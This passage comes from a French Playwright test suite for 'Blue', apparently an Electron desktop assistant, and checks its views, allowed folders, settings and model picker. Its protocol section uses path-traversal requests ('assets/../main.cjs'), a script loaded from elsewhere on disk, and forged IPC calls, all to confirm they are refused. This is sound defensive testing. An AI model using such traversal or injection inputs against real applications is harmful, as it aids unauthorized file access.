      const finP = await confirmer(), nomP = pdfs().find(n => /\.pdf$/.test(n)) || '', debutP = nomP ? fs.readFileSync(path.join(docs, nomP)).slice(0, 5).toString() : '';
      const annP = await cliquerAnnuler(); await attendre(500); const resteP = !!nomP && fs.existsSync(path.join(docs, nomP));
      await dire('Enregistre cette vue en HTML'); const finH = await confirmer(), nomH = pdfs().find(n => /\.html$/.test(n)) || '', html = nomH ? fs.readFileSync(path.join(docs, nomH), 'utf8') : '';
      const forgeV = await page.evaluate(async id => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.vue.enregistrer(987654, 'pdf')), await essai(() => window.bureau.vue.enregistrer(id, 'exe'))]; }, vR.id || 0);
      chk(typeof dansR === 'string' && /Ajoutée après/.test(dansR) && /J'enregistre la vue « Agenda : [^»]+ » en PDF, dans Documents \?/.test(carteP) && rienP && /C'est fait : « Agenda Du [^»]+\.pdf » est dans Documents\./.test(finP) && debutP === '%PDF-'
        && !!annP && !resteP && /\.html » est dans Documents\./.test(finH) && /<meta http-equiv="Content-Security-Policy" content="default-src 'none'/.test(html) && /Ajoutée après/.test(html) && !/<script/i.test(html)
        && forgeV.every(x => x === 'refusé') && recus.length === avantV && claude.requetes.length === avantC,
        '« Ouvrir la vue » refait la vue avec l\'agenda d\'aujourd\'hui ; « enregistre la vue en PDF » : une carte, rien avant ; puis un PDF dans le premier dossier permis, que « Annuler » met à la corbeille ; en HTML, la page garde sa règle qui l\'empêche de rien envoyer ; le processus principal refuse une vue fermée ou un autre format ; rien ne part',
        { dansR: String(dansR || '').slice(0, 200), carteP, rienP, finP, nomP, debutP, annP, resteP, finH, html: html.slice(0, 160), forgeV });
      /* (01/12/2026, la maquette validée de la vue) en tête de sa fenêtre : d'où elle vient, qu'elle ne peut rien envoyer, et
         « Enregistrer en PDF », qui pose la même carte que la phrase ; la page enregistrée ne porte pas cette barre */
      {
        const barreV = vR.id ? await lireL(vR.id, '(() => { const b = document.querySelector(".blue-vue-barre"), a = b && b.querySelector(".blue-vue-pdf"); return { texte: b ? b.querySelector("span").textContent : null, pdf: a ? a.textContent : null, haut: b ? Math.round(b.getBoundingClientRect().top + window.scrollY) : null }; })()') : null;
        const nCartes = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-carte').length);
        if (vR.id) await lireL(vR.id, '(() => { const a = document.querySelector(".blue-vue-pdf"); if (a) a.click(); return !!a; })()');
        await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-carte').length > n && !!document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]:not(:disabled)'), nCartes, { timeout: 8000, polling: 100 }).catch(() => {});
        const carteB = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), clicsB = await app.evaluate(() => global.blueEtat.vuePdf || 0);
        await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500);
        chk(!!barreV && barreV.texte === 'Construite sur cet ordinateur. Sans réseau : elle ne peut rien envoyer.' && barreV.pdf === 'Enregistrer en PDF' && barreV.haut === 0 && clicsB === 1 && /J'enregistre la vue « Agenda : [^»]+ » en PDF, dans Documents \?/.test(carteB) && !!html && !/blue-vue-barre/.test(html),
          'la fenêtre d\'une vue dit en tête d\'où elle vient (« Construite sur cet ordinateur. »), qu\'elle ne peut rien envoyer, et offre « Enregistrer en PDF », qui pose dans Blue la même carte que la phrase ; la page enregistrée ne porte pas cette barre', { barreV, clicsB, carteB: carteB.slice(0, 160), barreDansHtml: /blue-vue-barre/.test(html) });
      }
      /* toutes les fenêtres de vue, fermées par le processus principal (Playwright perd celles dont la page a tenté de partir) */
      await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().filter(w => /^Blue · /.test(w.getTitle())).forEach(w => w.close())).catch(() => {});
      await attendre(800);
      const aucune = await dire('Enregistre la vue en PDF');
      chk(/Aucune vue n'est ouverte/.test(aucune), 'sans vue ouverte, « enregistre la vue » le dit, sans carte', { aucune });
      try { fs.unlinkSync(f('vues-agenda.ics')); if (nomH) fs.unlinkSync(path.join(docs, nomH)); } catch (e) { }
    }

    console.log('═══ LES DOSSIERS PERMIS CHOISIS DEPUIS BLUE, ET L\'ACCUEIL DU PREMIER LANCEMENT');
    {
      /* le propriétaire, 14/11/2026 (« je valide ») : « ajoute un dossier permis » ouvre la fenêtre du système (en essai, le
         choix est donné), le dossier rejoint blue.json ; « Annuler » le retire ; jamais tout le dossier personnel ; « mes
         dossiers permis », « retire le dossier « … » des dossiers permis » ; et le mot d'accueil, une seule fois */
      const projets = path.join(tmp, 'Projets'); fs.mkdirSync(projets, { recursive: true }); fs.writeFileSync(path.join(projets, 'cahier.txt'), 'le cahier des charges\n');
      const choisir = p => app.evaluate((e, p) => { global.blueEtat.dossierChoisi = p; }, p), lu = () => JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8'));
      await choisir(projets);
      r = await dire('Ajoute un dossier permis'); const carteD = r; const finD = await confirmer();
      const apresD = lu(), vus = await page.evaluate(() => window.bureau.fichiers.lister().then(l => l.map(f => f.nom)));
      const liste = await dire('Mes dossiers permis'), lignesD = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('.blue-txt .blue-l')].map(l => ({ t: l.textContent, g: [...l.querySelectorAll('.blue-go-l')].map(b => b.dataset.l) })) : []; });
      const annuleD = await cliquerAnnuler(); const apresA = lu();
      await choisir(projets); r = await dire('Ajoute un dossier permis'); await confirmer();
      r = await dire('Retire le dossier « Projets » des dossiers permis'); await confirmer(); const apresR = lu();
      await choisir(path.parse(tmp).root); r = await dire('Autorise un autre dossier'); const tropLarge = await confirmer();
      await choisir(null); r = await dire('Ajoute un dossier permis'); const aucun = await confirmer();
      const nAvantAccueil = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      try { fs.unlinkSync(path.join(donnees, 'accueilli')); } catch (e) { }
      const premier = await page.evaluate(() => window.blueBureau.accueil()), second = await page.evaluate(() => window.blueBureau.accueil());
      /* ses gestes viennent une fois sa phrase écrite (elle est longue) */
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /^Bonjour, je suis Blue\./.test(x.textContent) && x.querySelector('[data-demander]')) && !window.blue.ile.engine.parle, nAvantAccueil, { timeout: 15000, polling: 200 }).catch(() => {});
      const accueil = await page.evaluate(n => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).find(x => /^Bonjour, je suis Blue\./.test(x.textContent)); return r ? { texte: (r.querySelector('.blue-txt') || {}).textContent || '', gestes: [...r.querySelectorAll('[data-demander]')].map(b => b.dataset.demander) } : null; }, nAvantAccueil);
      reglage();
      chk(/Je vous ouvre la fenêtre du système pour choisir un dossier/.test(carteD) && /^C'est fait : « Projets » est un dossier permis/.test(finD) && (apresD.racines || []).includes(projets) && vus.includes('cahier.txt')
        && lignesD.some(l => /^• Projets/.test(l.t) && l.g.join() === 'Retirer') && /Annuler/.test(annuleD || '') && !(apresA.racines || []).includes(projets) && !(apresR.racines || []).includes(projets),
        '« ajoute un dossier permis » : une carte, la fenêtre du système, puis le dossier rejoint blue.json et ses fichiers se lisent ; « mes dossiers permis » avec « Retirer » au bout ; « Annuler » le retire, « retire le dossier « … » » aussi', { carteD: carteD.slice(0, 120), finD: finD.slice(0, 120), racines: apresD.racines, vus, lignesD, annuleD, apresA: apresA.racines, apresR: apresR.racines });
      chk(/trop large/.test(tropLarge) && /aucun dossier choisi/.test(aucun) && premier === true && second === false && !!accueil && /Rien de ce que je lis ne part ailleurs/.test(accueil.texte) && accueil.gestes.join('|') === 'Que sais-tu faire ?|Ajoute un dossier permis|Mes réglages|Relie mon navigateur',
        'un disque entier est refusé, un choix abandonné ne change rien ; au premier lancement, un mot d\'accueil (ce qu\'il fait ici, rien ne part, de quoi commencer), une seule fois', { tropLarge: tropLarge.slice(0, 160), aucun: aucun.slice(0, 100), premier, second, accueil });
    }

    console.log('═══ SES RÉGLAGES, CHANGÉS DEPUIS BLUE');
    {
      /* le propriétaire, 14/11/2026 (« autre suggestion d'amélioration ? », puis « ok vas y ») : « mes réglages » les dit, un
         par ligne, « Changer » au bout ; une phrase en change un après sa carte, le processus principal l'écrit dans
         blue.json (le reste gardé tel quel) ; « Annuler » remet l'ancien ; des réglages illisibles ne sont pas écrasés ; un
         rappel « préviens-moi 10 minutes avant ma réunion de 15h » reste un rappel, dix minutes avant ; rien ne part */
      const avantR = recus.length, lu = () => JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8'));
      const annulerCarte = async () => { await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte button')].find(x => !x.hasAttribute('data-ok')); if (b) b.click(); }); await attendre(600); };
      reglage();
      r = await dire('Mes réglages');
      const lRe = (await lignesRep()).filter(l => /^• /.test(l.t));
      /* une heure qui n'est pas dans les quatre prochaines : « ma journée » ne se dit pas d'elle-même pendant la vérification */
      const hJ = (new Date().getHours() + 6) % 24;
      r = await dire('Dis-moi ma journée chaque matin à ' + hJ + 'h30');
      const carteJ = r, faitJ = await confirmer(), apresJ = lu(), carteMJ = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-carte-m')].pop() || {}).textContent || '');
      r = await dire('Préviens-moi 15 minutes avant mes rendez-vous'); await confirmer(); const apresP = lu();
      const deja = await dire('Préviens-moi un quart d\'heure avant mes réunions');
      r = await dire('Ouvre mes réunions dans l\'agenda'); await confirmer(); const apresRe = lu();
      r = await dire('Lance-toi au démarrage'); await confirmer(); const apresD = lu(), demarre = await app.evaluate(() => global.blueEtat.demarrage);
      const annule = await cliquerAnnuler(), apresA = lu(), plusDemarre = await app.evaluate(() => global.blueEtat.demarrage);
      const carteMode = await dire('Passe en mode réunion tout seul'); await annulerCarte();
      /* une heure loin de maintenant (dans trois heures) : la veille de 14 h 50, un rappel à 15 h moins dix serait déjà passé */
      const hR = (new Date().getHours() + 3) % 24, hAv = String((hR + 23) % 24).padStart(2, '0') + ':50';
      const unRappel = await dire('Préviens-moi 10 minutes avant ma réunion de ' + hR + 'h'); await annulerCarte();
      fs.writeFileSync(path.join(donnees, 'blue.json'), '{ illisible');
      r = await dire('Dis-moi ma journée chaque matin à ' + hJ + 'h45'); const rateI = await confirmer(), resteI = fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8');
      reglage();
      const garde = Object.keys(BASE).every(k => JSON.stringify(apresRe[k]) === JSON.stringify(BASE[k]));
      chk(lRe.length === 9 && lRe.every(l => l.g.length === 1 && l.g[0][0] === 'Changer') && lRe.some(l => /^• L'écran où je vis : l'écran principal/.test(l.t)) && lRe.some(l => /^• Me cacher devant un plein écran : oui/.test(l.t)) && lRe.some(l => /^• Vos discussions restent sur cet ordinateur : 30 jours/.test(l.t)) && lRe.some(l => /^• Ma journée, dite d'elle-même : seulement quand vous me la demandez/.test(l.t))
        && /Je change ce réglage \?/.test(carteJ) && new RegExp('chaque jour à ' + hJ + 'h30').test(carteJ) && /avant : seulement quand vous me la demandez/.test(carteJ) && carteMJ === 'Changé.' && /^C'est fait : ma journée, dite d'elle-même, chaque jour à /.test(faitJ) && apresJ.journee === hJ + ':30'
        && apresP.prevenir === 15 && /^C'est déjà réglé : vous prévenir avant un rendez-vous, 15 minutes avant\./.test(deja)
        && apresRe.reunions === 'agenda' && apresRe.journee === hJ + ':30' && apresRe.prevenir === 15 && garde
        && apresD.demarrage === true && demarre === true && /Annuler/.test(annule || '') && apresA.demarrage === false && plusDemarre === false && apresA.reunions === 'agenda'
        && /Le mode réunion : de lui-même, au début de chaque rendez-vous/.test(carteMode) && /Je programme ce rappel/.test(unRappel) && unRappel.includes(hAv) && /ma réunion/.test(unRappel)
        && /^Ce n'a pas été fait : vos réglages \(blue\.json\) sont illisibles ; corrigez-les, puis réessayez\./.test(rateI) && resteI === '{ illisible'
        && recus.length === avantR,
        'ses réglages depuis Blue : « mes réglages » un par ligne, « Changer » au bout ; « ma journée chaque matin à … », « préviens-moi 15 minutes avant mes rendez-vous », « ouvre mes réunions dans l\'agenda », « lance-toi au démarrage » : une carte, puis blue.json (le reste gardé) ; déjà réglé, il le dit ; « Annuler » remet l\'ancien ; « le mode réunion tout seul » a sa carte ; « préviens-moi 10 minutes avant ma réunion de 15h » reste un rappel, dix minutes avant ; illisibles, ils ne sont pas écrasés ; rien ne part',
        { lRe: lRe.length, faitJ: faitJ.slice(0, 80), carteMJ, journee: apresJ.journee, prevenir: apresP.prevenir, deja: deja.slice(0, 90), reunions: apresRe.reunions, garde, demarrage: [apresD.demarrage, demarre, apresA.demarrage, plusDemarre, apresA.reunions], annule, carteMode: carteMode.slice(0, 200), unRappel: unRappel.slice(0, 120), rateI: rateI.slice(0, 160), resteI, envois: recus.length - avantR });
      /* (l'idée 15 telle qu'écrite, rattrapée le 01/12/2026 : « un réglage dit combien de temps les garder ») la durée de
         garde des discussions : une carte, blue.json, et Blue suit sans redémarrer ; « Annuler » remet l'ancienne */
      {
        const gardeDe = () => page.evaluate(() => window.blue.garder ? window.blue.garder() : 'absent');
        const g0 = await gardeDe();
        r = await dire('Garde mes discussions 90 jours'); const carteG = r, faitG = await confirmer(), apresG = lu().discussions, g1 = await gardeDe();
        const annuleG = await cliquerAnnuler(), apresGA = lu().discussions, g2 = await gardeDe();
        r = await dire('Conserve mes discussions pendant un an'); await confirmer(); const apresAn = lu().discussions, g3 = await gardeDe();
        const dejaG = await dire('Garde mes discussions 365 jours'), tropG = await dire('Garde mes discussions 2 ans');
        r = await dire('Mes réglages'); const ditG = (await lignesRep()).filter(l => /discussions/.test(l.t)).map(l => l.t).join(' ');
        reglage(); await page.evaluate(() => window.blue.garder && window.blue.garder(30));
        chk(g0 === 30 && /Je change ce réglage \?/.test(carteG) && /Vos discussions restent sur cet ordinateur : 90 jours/.test(carteG) && /avant : 30 jours/.test(carteG) && /^C'est fait : vos discussions restent sur cet ordinateur, 90 jours\./.test(faitG) && apresG === 90 && g1 === 90
          && /Annuler/.test(annuleG || '') && apresGA === 30 && g2 === 30 && apresAn === 365 && g3 === 365 && /^C'est déjà réglé : vos discussions restent sur cet ordinateur, 365 jours\./.test(dejaG) && /^Combien de temps \?/.test(tropG) && /365 jours/.test(ditG) && recus.length === avantR,
          'combien de temps les discussions restent sur l\'ordinateur se règle depuis Blue (« garde mes discussions 90 jours », « … pendant un an ») : une carte, puis blue.json, et Blue suit sans redémarrer ; « Annuler » remet l\'ancienne durée ; au-delà d\'un an, il redemande ; « mes réglages » la dit ; rien ne part', { g0, carteG: carteG.slice(0, 200), faitG: faitG.slice(0, 100), apresG, g1, annuleG, apresGA, g2, apresAn, g3, dejaG: dejaG.slice(0, 100), tropG: tropG.slice(0, 80), ditG, envois: recus.length - avantR });
      }
    }

    console.log('═══ OUVRIR');
    r = await dire('Ouvre la messagerie');
    const ouverts = await app.evaluate(() => global.blueEtat.ouverts);
    chk(ouverts.includes('https://messagerie.exemple') && /J'ouvre Messagerie/.test(r), 'ouvrir une destination de la configuration', { ouverts, r });
    const autre = await page.evaluate(async () => { try { await window.bureau.ouvrir('https://ailleurs.exemple'); return 'accepté'; } catch (e) { return 'refusé'; } });
    chk(autre === 'refusé', 'une adresse hors de la configuration est refusée', autre);

    console.log('═══ LE PROTOCOLE DE BLUE');
    /* la page vient de blue://bureau, qui ne sert que les fichiers de Blue : un script pris ailleurs sur le disque (file:)
       ne se charge pas, et rien d'autre ne sort par ce protocole (le processus principal, le pont, le relais, ce qui
       remonte par « .. », un autre hôte) */
    const fuiteJs = path.join(tmp, 'fuite.js'); fs.writeFileSync(fuiteJs, 'window.FUITE = 1;');
    const fuite = await page.evaluate(async src => {
      const s = document.createElement('script'); s.src = src;
      const r = await Promise.race([new Promise(ok => { s.onload = () => ok('chargé'); s.onerror = () => ok('refusé'); document.head.appendChild(s); }), new Promise(ok => setTimeout(() => ok('rien'), 3000))]);
      return { r, fuite: window.FUITE === 1, page: location.href.split('#')[0] };
    }, require('url').pathToFileURL(fuiteJs).href);
    /* le refus de ce script, voulu par l'essai, n'est pas une erreur de Blue */
    for (let i = errs.length - 1; i >= 0; i--) if (/fuite\.js/.test(errs[i])) errs.splice(i, 1);
    const servis = await app.evaluate(async ({ net }) => {
      const st = async u => { try { return (await net.fetch(u)).status; } catch (e) { return 'erreur'; } };
      const o = {};
      for (const u of ['page.html', 'src/blue.js', 'assets/oeil-d-L.png', 'main.cjs', 'preload.cjs', 'assets/../main.cjs', 'src/../relais.cjs', 'relais.cjs', 'assets/corps.png.cjs']) o[u] = await st('blue://bureau/' + u);
      o['autre hôte'] = await st('blue://autre/page.html'); return o;
    });
    const servisOk = ['page.html', 'src/blue.js', 'assets/oeil-d-L.png'];
    chk(fuite.page === 'blue://bureau/page.html' && !fuite.fuite && fuite.r !== 'chargé' && servisOk.every(k => servis[k] === 200) && Object.keys(servis).filter(k => !servisOk.includes(k)).every(k => servis[k] === 404), 'la page vient de blue://bureau, qui ne sert que les fichiers de Blue ; un script pris ailleurs sur le disque ne se charge pas', { fuite, servis });
    /* ce que l'ancienne origine (file://) gardait sur le poste passe une fois dans la nouvelle : une fenêtre cachée y écrit
       comme l'ancien Blue, puis la page rechargée le reprend, sans remplacer ce qu'elle a déjà */
    await app.evaluate(async ({ BrowserWindow }, halo) => {
      const w = new BrowserWindow({ show: false }); await w.loadFile(halo);
      await w.webContents.executeJavaScript('localStorage.setItem("blue.bureau.essai.ancien", "repris"); localStorage.setItem("blue.bureau.essai.garde", "ancien"); true');
      w.destroy();
    }, path.join(__dirname, '..', 'bureau', 'halo.html'));
    await page.evaluate(() => localStorage.setItem('blue.bureau.essai.garde', 'nouveau'));
    fs.rmSync(path.join(donnees, 'stockage-repris'), { force: true });
    await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
    await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
    const repris = await page.evaluate(() => ({ protocole: location.protocol, ancien: localStorage.getItem('blue.bureau.essai.ancien'), garde: localStorage.getItem('blue.bureau.essai.garde') }));
    repris.marque = fs.existsSync(path.join(donnees, 'stockage-repris')); repris.etape = await app.evaluate(() => global.blueEtat.reprise);
    chk(repris.protocole === 'blue:' && repris.ancien === 'repris' && repris.garde === 'nouveau' && repris.marque, 'ce que l\'ancienne origine (file://) gardait sur le poste passe une fois dans la nouvelle, sans remplacer ce qu\'elle a déjà', repris);
    console.log('═══ L\'ESSAI DU 23/11/2026 : L\'IA D\'ABORD, LES NAVIGATEURS, LA CLÉ D\'NVIDIA');
    {
      /* le propriétaire, 23/11/2026, à l'essai du bureau : « ouvre chrome » et « ouvre youtube sur mon navigateur chrome »
         ne trouvaient rien (Chrome n'était pas parmi les applications offertes, la fin « sur mon navigateur chrome » cachait
         YouTube) ; puis « fais simple, tout doit passer par l'IA pour éviter ces erreurs stupides ». Un blue.json d'avant
         (sans « dabord », ses trois applications) : avec l'IA réglée, chaque demande part d'abord vers elle, puis passe par
         les outils ; les navigateurs du système s'ajoutent une fois à sa liste, et un navigateur retiré ne revient pas ;
         l'IA en panne laisse la demande aux règles du poste */
      fs.rmSync(path.join(donnees, 'navigateurs-offerts'), { force: true });
      fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(Object.assign({}, BASE, { ia: { url: BASE.ia.url, modeles: BASE.ia.modeles } })));
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
      await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const lireCfg = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')); } catch (e) { return {}; } };
      const carteD = () => page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '));
      const annulerD = async () => { const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length); await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte button')].find(x => !x.hasAttribute('data-ok')); if (b) b.click(); }); await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !window.blue.ile.engine.parle, n, { polling: 100, timeout: 6000 }).catch(() => {}); await attendre(400); };
      const appsD = (lireCfg().applications || []).map(a => a.nom), marque = fs.existsSync(path.join(donnees, 'navigateurs-offerts'));
      const r0 = recus.length, sys0 = await app.evaluate(() => global.blueEtat.navigateur.systeme.length), l0 = await app.evaluate(() => (global.blueEtat.lances || []).length);
      const yt = await dire('ouvre youtube sur mon navigateur chrome');
      const ouvertsD = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sys0);
      const ch = await dire('ouvre chrome'), carteCh = await carteD(); await confirmer();
      const calc = await dire('ouvre la calculatrice'), carteCalc = await carteD(); await confirmer();
      const lancesD = await app.evaluate((e, n) => (global.blueEtat.lances || []).slice(n), l0);
      /* la demande de chaque envoi : celle du dernier message de la personne (la consigne du système nomme aussi <demande>) */
      const demandes = recus.slice(r0).map(b => { try { const m = JSON.parse(b).messages || []; return (/<demande>([\s\S]*?)<\/demande>/.exec((m.filter(x => x.role === 'user').pop() || {}).content || '') || [])[1] || ''; } catch (e) { return '?'; } });
      /* (02/12/2026, son essai : « J'ouvre YouTube sur « gta - » ») l'IA d'abord rend sa recherche abîmée : quand sa phrase à elle
         dit déjà le site et ce qu'elle y cherche, ce sont ses mots qui valent, et sans carte (c'est elle qui demande) */
      const sysG = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const gta = await dire('cherche GTA6 dans youtube'), carteG = await carteD(), ouvertsG = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysG);
      chk(/^J'ouvre YouTube sur « GTA6 »/.test(gta) && !/gta -/.test(gta) && !carteG && ouvertsG.join() === 'https://www.youtube.com/results?search_query=GTA6',
        'l\'IA d\'abord, une recherche qu\'elle rend abîmée (« gta - ») : Blue lit les mots de la personne (« GTA6 »), et ouvre YouTube dessus sans carte, puisque c\'est elle qui le demande', { gta: gta.slice(0, 200), carteG: carteG.slice(0, 80), ouvertsG });
      /* Chrome retiré par la personne : les réglages relus (comme au prochain démarrage), il ne revient pas */
      const f = lireCfg(); f.applications = f.applications.filter(a => a.nom !== 'Google Chrome'); fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(f));
      const relus = await page.evaluate(async () => (await window.bureau.config()).applications.map(a => a.nom)), appsApres = (lireCfg().applications || []).map(a => a.nom);
      /* l'IA injoignable : la demande va aux règles du poste, sans dire la panne */
      const g = lireCfg(); g.ia = { url: 'http://127.0.0.1:9/v1/chat/completions', modeles: ['llama3.2'] }; fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(g));
      const panneD = await dire('ouvre la calculatrice'), cartePanne = await carteD(); await annulerD();
      chk(marque && ['Calculatrice', 'Word', 'Bloc-notes'].every(n => appsD.includes(n)) && appsD.includes('Google Chrome') && appsD.length > 3
        && /^J'ouvre YouTube/.test(yt) && ouvertsD.join() === 'https://www.youtube.com/'
        && /J'ouvre cette application/.test(ch) && /Google Chrome/.test(carteCh) && /J'ouvre cette application/.test(calc) && /Calculatrice/.test(carteCalc) && lancesD.join() === 'Google Chrome,Calculatrice'
        && demandes.length === 3 && /^ouvre youtube sur mon navigateur chrome$/.test(demandes[0]) && /^ouvre chrome$/.test(demandes[1]) && /^ouvre la calculatrice$/.test(demandes[2])
        && !relus.includes('Google Chrome') && !appsApres.includes('Google Chrome')
        && /J'ouvre cette application/.test(panneD) && /Calculatrice/.test(cartePanne) && !/IA|service|joindre/i.test(panneD),
        'ses mots exacts, l\'IA d\'abord : chaque demande part vers elle, puis passe par les outils du poste (« ouvre youtube sur mon navigateur chrome » : YouTube ; « ouvre chrome » : Google Chrome, ajouté une fois aux applications d\'un blue.json d\'avant ; « ouvre la calculatrice », réécrite par elle : sa carte) ; Chrome retiré par la personne ne revient pas ; l\'IA injoignable laisse la demande aux règles du poste, sans dire sa panne',
        { appsD, marque, yt, ouvertsD, ch, carteCh: carteCh.slice(0, 160), calc, lancesD, demandes, relus, appsApres, panneD, cartePanne: cartePanne.slice(0, 160) });
      reglage();
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
    }
    console.log('═══ LE CHOIX DU MODÈLE (27/11/2026)');
    {
      /* le propriétaire, 27/11/2026 : « il faut implémenter un bouton comme dans claude web pour changer le modèle ia ».
         blue.json donne deux modèles : la page les reçoit avec leurs noms, le bouton les propose sous le champ, et le choix
         part par le pont jusqu'au service ; un nom que blue.json ne donne pas, forgé par la page, ne compte pas */
      fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(Object.assign({}, BASE, { ia: Object.assign({}, BASE.ia, { modeles: ['llama3.2', 'mistralai/mistral-large-4-1t-a52b'] }) })));
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
      await page.evaluate(() => { localStorage.removeItem('blue.bureau.modele'); window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); window.blue.ile.expand('prompt'); });
      /* sans le bouton (le code d'avant), chaque lecture rend du vide, et la vérification dit ✘ */
      const clicM = sel => page.evaluate(s => { const e = document.querySelector(s); if (e) e.click(); return !!e; }, sel);
      await page.waitForFunction(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return !b || !b.hidden; }, null, { polling: 100, timeout: 6000 }).catch(() => {});
      const etatM = await page.evaluate(async () => (await window.bureau.ia.etat()).modeles);
      const boutonM = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return { visible: !!b && !b.hidden, texte: b ? b.textContent : null }; });
      await clicM('#blueIle [data-r="modeleBtn"]'); await attendre(200);
      const itemsM = await page.evaluate(() => [...document.querySelectorAll('#blueIle [data-r="menuModele"] [data-modele]')].map(b => b.dataset.modele + '=' + b.querySelector('.blue-mm-n').textContent));
      await clicM('#blueIle [data-r="menuModele"] [data-modele="mistralai/mistral-large-4-1t-a52b"]'); await attendre(200);
      const c0 = cles.length, repM = await dire('Raconte-moi une histoire courte sur un phare');
      const vers = cles.slice(c0).map(x => x.modele);
      /* forgé par la page : un modèle que blue.json ne donne pas */
      const c1 = cles.length; await page.evaluate(() => window.bureau.ia.appeler([{ role: 'user', content: '<demande>Bonjour</demande>' }], true, 'forge-modele', false, 'gpt-intrus'));
      const forge = cles.slice(c1).map(x => x.modele);
      const garde = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return { cle: localStorage.getItem('blue.bureau.modele'), texte: b ? b.textContent : null }; });
      chk((etatM || []).map(m => m.id + '=' + m.nom).join() === 'llama3.2=llama3.2,mistralai/mistral-large-4-1t-a52b=Mistral Large 4' && boutonM.visible && boutonM.texte === 'Automatique'
        && itemsM.join() === '=Automatique,llama3.2=llama3.2,mistralai/mistral-large-4-1t-a52b=Mistral Large 4' && vers.join() === 'mistralai/mistral-large-4-1t-a52b' && !!repM
        && forge.join() === 'llama3.2' && garde.cle === 'mistralai/mistral-large-4-1t-a52b' && garde.texte === 'Mistral Large 4',
        'le bouton du choix du modèle : blue.json donne deux modèles, la page les reçoit avec leurs noms et les propose sous le champ ; le modèle choisi part par le pont jusqu\'au service ; un nom forgé par la page ne compte pas',
        { etatM, boutonM, itemsM, vers, repM: String(repM).slice(0, 120), forge, garde });
      await page.evaluate(() => localStorage.removeItem('blue.bureau.modele'));
      reglage();
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
    }
    console.log('═══ LA BULLE FLOTTANTE SUR LE BUREAU (29/11/2026)');
    {
      /* le propriétaire, 29/11/2026, après l'aperçu : « c'est top, go ». Posé ailleurs qu'en haut, Blue a besoin de tout
         l'écran de travail : sa fenêtre le couvre (transparente, les clics la traversent sauf sur lui), et le mode se garde
         dans fenetre.json ; un clic sur lui ouvre la discussion à côté ; remis en haut, la fenêtre garde la taille de l'écran de
         travail (02/12/2026 : elle ne change plus de taille d'un mode à l'autre, pour que Blue vole sans saut ; elle faisait
         720 × 490 en haut avant) */
      const bornesF = () => app.evaluate(({ BrowserWindow, screen }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { b: w.getBounds(), wa: screen.getPrimaryDisplay().workArea }; });
      const lireF = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'fenetre.json'), 'utf8')).mode; } catch (e) { return null; } };
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(400);
      const f0 = await bornesF();
      const poseF = await page.evaluate(async () => typeof window.blue.flotter === 'function' ? await window.blue.flotter({ x: 300, y: 300 }) : 'absent'); await attendre(500);
